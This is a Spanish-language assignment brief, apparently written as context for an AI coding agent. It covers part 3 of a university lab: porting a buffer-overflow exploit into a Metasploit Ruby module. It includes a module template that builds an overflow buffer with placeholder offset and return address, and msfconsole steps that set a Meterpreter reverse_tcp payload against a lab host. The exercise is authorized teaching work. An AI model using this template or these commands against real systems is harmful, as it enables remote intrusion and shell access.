# Trabajo Final SSI — Contexto y Parte 3 (Módulo de Metasploit)

> Documento de contexto para Claude Code.
> Asignatura: **Seguridad de Sistemas Informáticos**. Entorno de **laboratorio controlado y con autorización** del profesorado.

---

## 1. Contexto general del trabajo

El trabajo final consiste en explotar una vulnerabilidad de tipo **Buffer Overflow** sobre un binario asignado a cada grupo. El binario corre como servicio de red en el laboratorio:

- **Dirección:** `10.6.31.40`
- **Puerto:** `42XX`, donde `XX` = número de grupo (ej. grupo SSI01 → puerto `4201`).

El trabajo se divide en cuatro partes encadenadas (hay que completar cada una para desbloquear la siguiente, salvo la cuarta):

| Parte | Objetivo | Entregable principal |
|-------|----------|----------------------|
| **1** | Crear una app en C (TUI) e **introducir deliberadamente** un Buffer Overflow que redirija la ejecución a una función `win` que lee `./flag.txt`. Desarrollar un exploit propio. | Código C + Makefile + binario + exploit (Bash/Python) |
| **2** | Desarrollar un exploit funcional **para el binario del profesorado**, redirigiendo la ejecución a `execute_cmd` (que lanza `/bin/bash` vía `system()`). Recuperar `/flag/flag.txt`. | Exploit (Bash/Python) que recibe `IP` y `puerto` como argumentos + flag |
| **3** | Portar esa explotación a un **módulo de Metasploit en Ruby**, compatible con payloads y verificado con Meterpreter. | Módulo `.rb` para Metasploit |
| **4** | Documento técnico (Markdown, máx. 6 páginas, sin imágenes) describiendo el proceso. | Documento `.md` |

**Punto clave para la Parte 3:** la vulnerabilidad y los detalles de explotación (offset hasta sobrescribir la dirección de retorno, arquitectura 32/64 bits, dirección objetivo, bad chars, comportamiento del servicio) **ya se conocen de la Parte 2**. La Parte 3 reutiliza ese conocimiento y lo empaqueta como módulo reutilizable.

### Emulación local del servicio

Para pruebas sin tocar el servicio remoto:

```bash
socat TCP-LISTEN:PUERTO,reuseaddr,fork EXEC:./binario
```

Se recomienda desarrollar y depurar **siempre en local** antes de lanzar contra `10.6.31.40`.

---

## 2. Parte 3 — Módulo de explotación para Metasploit

### 2.1 Qué se pide exactamente

1. Desarrollar un **nuevo módulo de explotación** en **Ruby** para Metasploit que explote **remotamente** la vulnerabilidad ya identificada.
2. El módulo debe ser **compatible con los payloads** soportados por el sistema remoto, permitiendo ejecutar cualquiera de ellos.
3. Verificar su funcionamiento con, al menos, el payload **Meterpreter**.
4. Validar el módulo en un **entorno limpio** con una instalación **estándar** de Metasploit (que no dependa de configuraciones particulares de la máquina de desarrollo).

### 2.2 De exploit "a mano" a módulo de Metasploit

La Parte 2 ya genera un stack con la estructura:

```
[ relleno hasta EIP/RIP ][ dirección de retorno controlada ][ ... ]
```

En la Parte 3, en lugar de saltar a `execute_cmd`, el objetivo es que **Metasploit inyecte su propio payload** (p. ej. Meterpreter) y redirija el flujo hacia él. Es decir, la dirección de retorno controlada ya no apunta a una función fija del binario, sino que el framework coloca y ejecuta el `payload.encoded`.

### 2.3 Anatomía de un módulo de exploit remoto (plantilla Ruby)

Esta es la **estructura estándar** de un módulo `Msf::Exploit::Remote` basado en TCP. Los valores concretos (offset, `Ret`, `BadChars`, `Space`, `Arch`) salen de tu análisis del binario en la Parte 2:

```ruby
##
# Módulo de explotación - Buffer Overflow remoto (trabajo SSI)
##

class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'Buffer Overflow - Binario SSI grupo XX',
      'Description'    => %q{
        Explota un desbordamiento de búfer en el servicio del laboratorio
        redirigiendo la ejecución al payload proporcionado por Metasploit.
      },
      'Author'         => ['Grupo SSIXX'],
      'License'        => MSF_LICENSE,
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,          # o ARCH_X64 según el binario
      'Payload'        => {
        'Space'        => 400,               # espacio disponible real
        'BadChars'     => "\x00\x0a\x0d",    # ajustar tras análisis
      },
      'Targets'        => [
        [ 'Target XX (offset + ret)',
          {
            'Offset' => 112,                 # relleno hasta RET (de la Parte 2)
            'Ret'    => 0xXXXXXXXX           # dirección de salto (jmp esp, etc.)
          }
        ]
      ],
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-01-01'
    ))

    register_options([
      Opt::RPORT(42XX)                       # puerto por defecto del grupo
    ])
  end

  def exploit
    connect

    buffer  = rand_text(target['Offset'])    # relleno
    buffer << [target.ret].pack('V')         # dirección de retorno (little-endian 32b)
    buffer << make_nops(16)                   # colchón de NOPs (si procede)
    buffer << payload.encoded                  # payload de Metasploit

    print_status("Enviando #{buffer.length} bytes al objetivo...")
    sock.put(buffer)

    handler                                    # entrega la sesión (Meterpreter, etc.)
    disconnect
  end
end
```

> **Nota sobre arquitectura:** si el objetivo es 64 bits, usa `ARCH_X64` y empaqueta las direcciones con `pack('Q')` (8 bytes) en lugar de `pack('V')` (4 bytes). El `Offset`, el gadget de retorno y el tamaño del payload dependen del binario concreto de tu grupo.

### 2.4 Piezas que debes rellenar desde tu análisis

- **`Offset`** — bytes exactos hasta sobrescribir la dirección de retorno. Lo obtuviste en la Parte 2 (patrón cíclico / `pattern_create` + `pattern_offset`).
- **`Ret`** — a dónde saltar. En un BOF clásico suele ser un gadget tipo `jmp esp` / `call esp`, o la dirección de la zona donde cae el payload. Depende de protecciones (NX, ASLR) del binario.
- **`BadChars`** — bytes que el servicio corrompe o corta (típicos: `\x00`, `\x0a`, `\x0d`). Esenciales para que `payload.encoded` sea válido.
- **`Space`** — espacio real disponible para el payload.
- **`Arch` / `Platform`** — 32 vs 64 bits, Linux.

### 2.5 Compatibilidad con payloads

El enunciado pide que el módulo funcione con **cualquier payload** soportado, no con uno fijo. Para lograrlo:

- No codifiques un shellcode a mano: usa `payload.encoded`, que Metasploit genera según el payload que elija el usuario (`set PAYLOAD ...`).
- Declara correctamente `Space`, `BadChars` y `Arch` para que el framework pueda seleccionar/codificar payloads compatibles.
- Usa `handler` al final para que el framework establezca la sesión del payload que toque (shell, Meterpreter, etc.).

### 2.6 Dónde colocar el módulo y cómo cargarlo

Ruta de módulos de usuario (no toca la instalación global):

```bash
mkdir -p ~/.msf4/modules/exploits/ssi
cp exploit_ssiXX.rb ~/.msf4/modules/exploits/ssi/
```

Dentro de `msfconsole`:

```text
reload_all
use exploit/ssi/exploit_ssiXX
info
show options
set RHOSTS 10.6.31.40
set RPORT 42XX
set PAYLOAD linux/x86/meterpreter/reverse_tcp   # o x64 según binario
set LHOST <tu_ip>
set LPORT 4444
check          # si lo implementas
exploit
```

### 2.7 Verificación con Meterpreter

1. Levanta el binario en local con `socat` (ver §1).
2. Apunta el módulo a `127.0.0.1` y el puerto local.
3. Usa un payload Meterpreter `reverse_tcp` acorde a la arquitectura.
4. Comprueba que obtienes sesión: `sessions -i 1`, `sysinfo`, `getuid`.
5. Recupera la flag: `cat /flag/flag.txt` desde la sesión.

### 2.8 Validación en entorno limpio

El módulo debe funcionar en una instalación estándar. Para comprobarlo:

- Prueba en una VM/contenedor con Metasploit recién instalado y **solo** el `.rb` copiado en `~/.msf4/modules/...`.
- No debe depender de variables de entorno, rutas absolutas de tu máquina, ni ficheros auxiliares externos.
- Todo lo necesario (offset, ret, badchars) debe estar **dentro del módulo** o expuesto como opciones.

### 2.9 Errores habituales a vigilar

- Little-endian mal empaquetado (`pack('V')` 32b vs `pack('Q')` 64b).
- `BadChars` incompletos → el payload se corrompe y la sesión no llega.
- `Space` insuficiente para el payload elegido.
- Olvidar `handler` → el exploit "dispara" pero no se establece la sesión.
- Mezclar arquitectura del payload con la del binario (x86 vs x64).
- Depender de ASLR desactivado en local pero activo en remoto.

---

## 3. Entregable de la Parte 3

- **Código fuente en Ruby** del módulo de explotación para Metasploit, listo para usar (`.rb`).

## 4. Checklist Parte 3

- [ ] Módulo `.rb` con la estructura `Msf::Exploit::Remote::Tcp`.
- [ ] `Offset`, `Ret`, `BadChars`, `Space`, `Arch` rellenados desde el análisis de la Parte 2.
- [ ] Usa `payload.encoded` (compatible con cualquier payload).
- [ ] Opciones `RHOSTS` / `RPORT` configurables; `RPORT` por defecto = `42XX`.
- [ ] Probado en local con `socat`.
- [ ] Sesión **Meterpreter** verificada (`sysinfo`, `getuid`).
- [ ] Flag `/flag/flag.txt` recuperada.
- [ ] Validado en instalación limpia de Metasploit.

---

*Uso estrictamente académico, sobre el binario asignado al grupo y en el entorno de laboratorio autorizado por el profesorado.*
